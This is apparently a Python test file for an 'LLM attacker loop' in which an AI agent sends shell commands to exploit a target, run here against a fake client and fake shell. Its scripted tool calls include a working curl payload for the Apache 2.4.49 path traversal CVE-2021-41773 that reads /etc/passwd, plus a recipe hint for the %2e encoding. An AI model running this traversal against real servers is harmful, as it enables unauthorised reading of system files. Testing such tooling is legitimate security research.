"""Offline test for the LLM attacker loop — no anthropic package, no API key, no live target.

Run:  python -m pipeline.attacker.test_llm_runner
Injects a fake Anthropic client (scripted tool_use turns) and a fake shell (canned target
responses) so the loop, proof detection, and step accounting are verified deterministically.
"""

from __future__ import annotations

import sys
from types import SimpleNamespace

from pipeline.attacker.llm_runner import ExploitResult, LLMExploitRunner, Target, build_objective


# --- fakes ---------------------------------------------------------------- #
def _text(t):
    return SimpleNamespace(type="text", text=t)


def _tool(call_id, command):
    return SimpleNamespace(type="tool_use", id=call_id, name="run_shell", input={"command": command})


class FakeClient:
    """Replays a scripted list of assistant turns; ignores the conversation state."""

    def __init__(self, turns):
        self._turns = list(turns)
        self.calls = 0
        self.messages = self  # so runner.client.messages.create works

    def create(self, **_kwargs):
        turn = self._turns[self.calls] if self.calls < len(self._turns) else [_text("I give up.")]
        self.calls += 1
        return SimpleNamespace(content=turn, stop_reason="tool_use")


class FakeShell:
    """Returns /etc/passwd contents only for a correctly-formed traversal command."""

    def __init__(self):
        self.seen = []

    def __call__(self, command: str) -> str:
        self.seen.append(command)
        if "%2e" in command and "etc/passwd" in command:
            return "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin"
        if "etc/passwd" in command:  # naive attempt without the traversal trick -> blocked
            return "<!DOCTYPE html><html><body>404 Not Found</body></html>"
        return "HTTP/1.1 200 OK\nApache/2.4.49 (Unix)"


# --- tests ---------------------------------------------------------------- #
def test_success_on_traversal():
    target = Target(base_url="http://target:8080", cve="CVE-2021-41773")
    client = FakeClient(
        turns=[
            [_text("Probing."), _tool("c1", "curl -s http://target:8080/")],
            [_text("Trying naive path."), _tool("c2", "curl -s http://target:8080/etc/passwd")],
            [
                _text("Encoding the traversal."),
                _tool("c3", "curl -s --path-as-is 'http://target:8080/cgi-bin/.%2e/.%2e/.%2e/etc/passwd'"),
            ],
        ]
    )
    shell = FakeShell()
    result = LLMExploitRunner(target, client=client, shell=shell).run()
    assert isinstance(result, ExploitResult)
    assert result.success, "should detect proof on the traversal command"
    assert result.matched_signal == "root:x:0:0"
    assert result.steps == 3, result.steps
    assert len(result.transcript) == 3
    print("PASS test_success_on_traversal:", result.render().splitlines()[0])


def test_failure_budget_exhausted():
    target = Target(base_url="http://target:8080")
    # Model keeps sending harmless probes; never lands the exploit.
    client = FakeClient(turns=[[_tool(f"c{i}", "curl -s http://target:8080/")] for i in range(10)])
    result = LLMExploitRunner(target, client=client, shell=FakeShell(), max_steps=4).run()
    assert not result.success
    assert result.steps == 4, result.steps
    print("PASS test_failure_budget_exhausted:", result.render().splitlines()[0])


def test_objective_includes_only_provided_hints():
    full = Target(
        base_url="http://t:8080",
        cve="CVE-2021-41773",
        description="Path traversal in Apache 2.4.49.",
        recipe="Use %2e-encoded ../ against /cgi-bin/.",
    )
    bare = Target(base_url="http://t:8080")
    obj_full = build_objective(full)
    obj_bare = build_objective(bare)
    # everything present when set
    assert "CVE-2021-41773" in obj_full and "Path traversal" in obj_full and "%2e" in obj_full
    # nothing leaked when unset
    assert "CVE" not in obj_bare and "description" not in obj_bare.lower()
    assert len(obj_full) > len(obj_bare)
    print("PASS test_objective_includes_only_provided_hints")


def main() -> int:
    test_success_on_traversal()
    test_failure_budget_exhausted()
    test_objective_includes_only_provided_hints()
    print("\nAll offline attacker tests passed.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
